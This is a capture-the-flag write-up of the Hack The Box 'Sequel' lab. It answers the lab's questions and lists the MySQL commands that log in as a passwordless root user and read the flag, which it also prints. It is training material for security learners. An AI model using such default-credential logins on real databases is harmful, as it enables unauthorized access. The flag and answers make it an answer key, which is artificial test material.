# Hack The Box - Starting Point - Sequel


## During our scan, which port do we find serving MySQL?

- Answer: 3306

## What community-developed MySQL version is the target running?

- Answer: MariaDB

## When using the MySQL command line client, what switch do we need to use in order to specify a login username?

- Answer: -u

## Which username allows us to log into this MariaDB instance without providing a password?

- Answer: root

## In SQL, what symbol can we use to specify within the query that we want to display everything inside a table?

- Answer: *

## In SQL, what symbol do we need to end each query with?

- Answer: ;

## There are three databases in this MySQL instance that are common across all MySQL instances. What is the name of the fourth that's unique to this host?

- Answer: htb

## What is the command in MySQL to select a database to interact with?

- Answer: use

## What is the command in MySQL to show the different columns for a given table?

- Answer: describe

## Which table has a column named "flag"?

- Answer: config

## Root Flag

- Command: mysql -h <HTB-MACHIENE-IP> -u root --skip-ssl

- Command: SHOW databases;

- Command: SHOW tables;

- Command: use htb;

- Command: SELECT * FROM config;

- Answer: 7b4bec00d1a39e3dd4e021ec3d915da8
